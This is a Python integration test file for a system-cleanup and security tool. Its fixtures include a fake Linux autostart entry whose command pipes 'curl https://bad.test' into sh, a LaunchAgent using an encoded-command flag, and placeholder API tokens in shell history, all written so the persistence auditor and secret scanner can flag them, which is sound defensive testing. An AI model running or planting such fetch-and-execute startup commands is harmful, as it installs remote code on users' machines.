"""
tests/integration/test_security_and_dev_bloat.py
Tests for Persistence Auditor, Redacted Secret/History Scanner, Stale Dev Artifact
Cleaner, Docker/WSL/Xcode Bloat Analyzer, AI Markdown Report, and MCP tools.
"""

from __future__ import annotations

import os
import plistlib
from datetime import datetime, timedelta, timezone
from pathlib import Path

import httpx
import pytest

from src.ai import report as report_mod
from src.api.app import create_app
from src.config import Settings
from src.core import dev_bloat as dev_bloat_mod
from src.core.dev_bloat import (
    analyze_platform_bloat_sync,
    clean_stale_artifacts_sync,
    scan_stale_dev_artifacts_sync,
)
from src.core.guards import PathGuard
from src.db.repository import PurgerRepository
from src.exceptions import SecurityViolationError
from src.mcp_server import create_purger_mcp
from src.models.contracts import AIStatusResponse
from src.security.persistence import audit_persistence_sync, toggle_user_persistence_item
from src.security.secrets import remediate_secret_finding, scan_secrets_sync


@pytest.mark.integration
def test_persistence_auditor_cross_os_and_toggle_safety(tmp_path: Path) -> None:
    # Linux XDG autostart + malicious curl flag + reversible quarantine toggle
    lin_home = tmp_path / "lin"
    autostart = lin_home / ".config" / "autostart"
    autostart.mkdir(parents=True)
    bad_desktop = autostart / "updater.desktop"
    bad_desktop.write_text(
        "[Desktop Entry]\nName=FakeUpdater\nExec=sh -c 'curl https://bad.test | sh'\n",
        encoding="utf-8",
    )
    audit = audit_persistence_sync(platform_id="linux", user_home=lin_home)
    flagged = [i for i in audit.items if i.name == "FakeUpdater"]
    assert len(flagged) == 1
    assert flagged[0].risk_level == "high"
    assert flagged[0].can_disable is True

    enabled, _ = toggle_user_persistence_item(
        location=str(bad_desktop),
        enable=False,
        user_home=lin_home,
    )
    assert enabled is False
    disabled_path = bad_desktop.with_name("updater.desktop.purger-disabled")
    assert disabled_path.is_file()

    enabled_again, _ = toggle_user_persistence_item(
        location=str(disabled_path),
        enable=True,
        user_home=lin_home,
    )
    assert enabled_again is True
    assert bad_desktop.is_file()

    # Refuses toggling outside allowed user startup dirs
    outside = tmp_path / "evil.desktop"
    outside.write_text("x", encoding="utf-8")
    with pytest.raises(SecurityViolationError):
        toggle_user_persistence_item(location=str(outside), enable=False, user_home=lin_home)

    # macOS LaunchAgent with encoded PowerShell / missing target
    mac_home = tmp_path / "mac"
    agents = mac_home / "Library" / "LaunchAgents"
    agents.mkdir(parents=True)
    plist_p = agents / "com.demo.helper.plist"
    plist_p.write_bytes(
        plistlib.dumps(
            {
                "Label": "com.demo.helper",
                "ProgramArguments": ["/nonexistent/bin/helper", "-EncodedCommand", "AAAA"],
            }
        )
    )
    mac_audit = audit_persistence_sync(platform_id="darwin", user_home=mac_home)
    assert any(i.name == "com.demo.helper" and i.risk_level == "high" for i in mac_audit.items)


@pytest.mark.integration
def test_secret_scanner_redaction_and_history_scrub(tmp_path: Path) -> None:
    home = tmp_path / "home"
    local = home / "AppData" / "Local"
    home.mkdir(parents=True)
    raw_secret = "ghp_1234567890abcdefghij1234567890abcd"
    hist = home / ".bash_history"
    hist.write_text(
        f"git status\nexport GH_TOKEN={raw_secret}\necho done\n",
        encoding="utf-8",
    )
    random_doc = home / "notes.txt"
    random_doc.write_text("do not scrub", encoding="utf-8")

    db_path = tmp_path / "purger.db"
    guard = PathGuard(user_home=home, local_app_data=local, platform_id="windows")
    repo = PurgerRepository(db_path, guard)

    res = scan_secrets_sync(guard=guard)
    assert len(res.findings) == 1
    assert raw_secret not in res.model_dump_json()
    finding = res.findings[0]
    assert finding.line_number == 2
    assert "..." in finding.redacted_preview

    # Scrub refuses non-history files
    with pytest.raises(SecurityViolationError):
        remediate_secret_finding(
            file_path=str(random_doc),
            action="scrub_history_line",
            line_number=1,
            guard=guard,
            repo=repo,
        )

    # Scrub removes ONLY matching secret line cleanly
    msg = remediate_secret_finding(
        file_path=str(hist),
        action="scrub_history_line",
        line_number=2,
        guard=guard,
        repo=repo,
    )
    assert "Scrubbed" in msg
    remaining = hist.read_text(encoding="utf-8")
    assert raw_secret not in remaining
    assert "git status" in remaining
    assert "echo done" in remaining


@pytest.mark.integration
def test_stale_dev_artifact_scan_and_safety_gating(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "dev_home"
    old_proj = home / "old_web_app"
    old_nm = old_proj / "node_modules"
    old_nm.mkdir(parents=True)
    old_pkg = old_proj / "package.json"
    old_pkg.write_text('{"name":"old"}', encoding="utf-8")
    (old_nm / "bundle.js").write_bytes(b"b" * (2 * 1024 * 1024))

    fresh_proj = home / "active_py_app"
    fresh_venv = fresh_proj / ".venv"
    fresh_venv.mkdir(parents=True)
    (fresh_proj / "pyproject.toml").write_text("[project]\nname='active'\n", encoding="utf-8")
    (fresh_venv / "pyvenv.cfg").write_text("home = /usr\n", encoding="utf-8")
    (fresh_venv / "lib.bin").write_bytes(b"v" * (2 * 1024 * 1024))

    no_manifest = home / "orphan_dir" / "node_modules"
    no_manifest.mkdir(parents=True)
    (no_manifest / "x.js").write_bytes(b"x" * (2 * 1024 * 1024))

    stale_ts = (datetime.now(timezone.utc) - timedelta(days=90)).timestamp()
    os.utime(old_pkg, (stale_ts, stale_ts))
    os.utime(old_nm, (stale_ts, stale_ts))

    guard = PathGuard(
        user_home=home,
        local_app_data=home / "AppData" / "Local",
        platform_id="windows",
    )
    repo = PurgerRepository(tmp_path / "purger.db", guard)

    scan = scan_stale_dev_artifacts_sync(guard=guard, stale_days_threshold=60)
    found_paths = {Path(a.path) for a in scan.artifacts}
    assert old_nm.resolve() in found_paths
    assert fresh_venv.resolve() not in found_paths
    assert no_manifest.resolve() not in found_paths

    with pytest.raises(SecurityViolationError):
        clean_stale_artifacts_sync(
            artifact_paths=[str(fresh_venv)],
            stale_days_threshold=60,
            guard=guard,
            repo=repo,
        )
    with pytest.raises(SecurityViolationError):
        clean_stale_artifacts_sync(
            artifact_paths=[str(no_manifest)],
            stale_days_threshold=60,
            guard=guard,
            repo=repo,
        )

    recycled_calls: list[str] = []
    monkeypatch.setattr(dev_bloat_mod, "send2trash", lambda p: recycled_calls.append(p))
    clean_res = clean_stale_artifacts_sync(
        artifact_paths=[str(old_nm)],
        stale_days_threshold=60,
        guard=guard,
        repo=repo,
    )
    assert clean_res.total_bytes_freed >= 2 * 1024 * 1024
    assert recycled_calls == [str(old_nm.resolve())]


_PROJECT_ROOT = Path(__file__).resolve().parents[2]


@pytest.mark.integration
@pytest.mark.asyncio
async def test_platform_bloat_ai_report_routes_and_mcp(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    home = tmp_path / "user"
    local = home / "AppData" / "Local"
    vhdx = local / "Docker" / "wsl" / "disk" / "docker_data.vhdx"
    vhdx.parent.mkdir(parents=True)
    vhdx.write_bytes(b"d" * 4096)

    raw_key = "gsk_1234567890abcdef1234567890abcdef"
    (home / ".zsh_history").write_text(f"export GROQ_API_KEY={raw_key}\n", encoding="utf-8")

    guard = PathGuard(user_home=home, local_app_data=local, platform_id="windows")
    db_path = tmp_path / "purger.db"
    settings = Settings(PURGER_DB_PATH=db_path)
    repo = PurgerRepository(db_path, guard)

    plat = analyze_platform_bloat_sync(guard=guard, platform_id="windows")
    assert any(i.provider == "docker" and i.size_bytes == 4096 for i in plat.items)

    monkeypatch.setattr(
        report_mod,
        "probe_ollama",
        lambda **_kw: AIStatusResponse(
            ollama_reachable=False,
            ollama_host="http://127.0.0.1:11434",
            configured_model="qwen2.5:3b",
            installed_models=[],
            model_ready=False,
            reason="Offline",
        ),
    )

    token = "sec-dev-route-token-1234567890"
    app = create_app(
        settings=settings,
        guard=guard,
        repo=repo,
        session_token=token,
        project_root=_PROJECT_ROOT,
    )
    headers = {"X-Purger-Token": token}
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1"
    ) as api:
        r_pers = await api.get("/api/v1/security/persistence", headers=headers)
        assert r_pers.status_code == 200
        r_sec = await api.get("/api/v1/security/secrets", headers=headers)
        assert r_sec.status_code == 200
        assert raw_key not in r_sec.text
        r_plat = await api.get("/api/v1/dev/platform-bloat", headers=headers)
        assert r_plat.status_code == 200
        r_rep_offline = await api.post(
            "/api/v1/ai/report",
            headers=headers,
            json={"include_llm_summary": True},
        )
        assert r_rep_offline.status_code == 503

        r_rep = await api.post(
            "/api/v1/ai/report",
            headers=headers,
            json={"include_llm_summary": False},
        )
        assert r_rep.status_code == 200
        md = r_rep.json()["markdown"]
        assert "## 2. Startup & Persistence Audit" in md
        assert raw_key not in md

    mcp = create_purger_mcp(settings=settings, guard=guard, repo=repo)
    names = {t.name for t in await mcp.list_tools()}
    assert {
        "purger_audit_persistence",
        "purger_scan_secrets",
        "purger_scan_stale_dev",
        "purger_platform_bloat",
        "purger_generate_report",
    }.issubset(names)
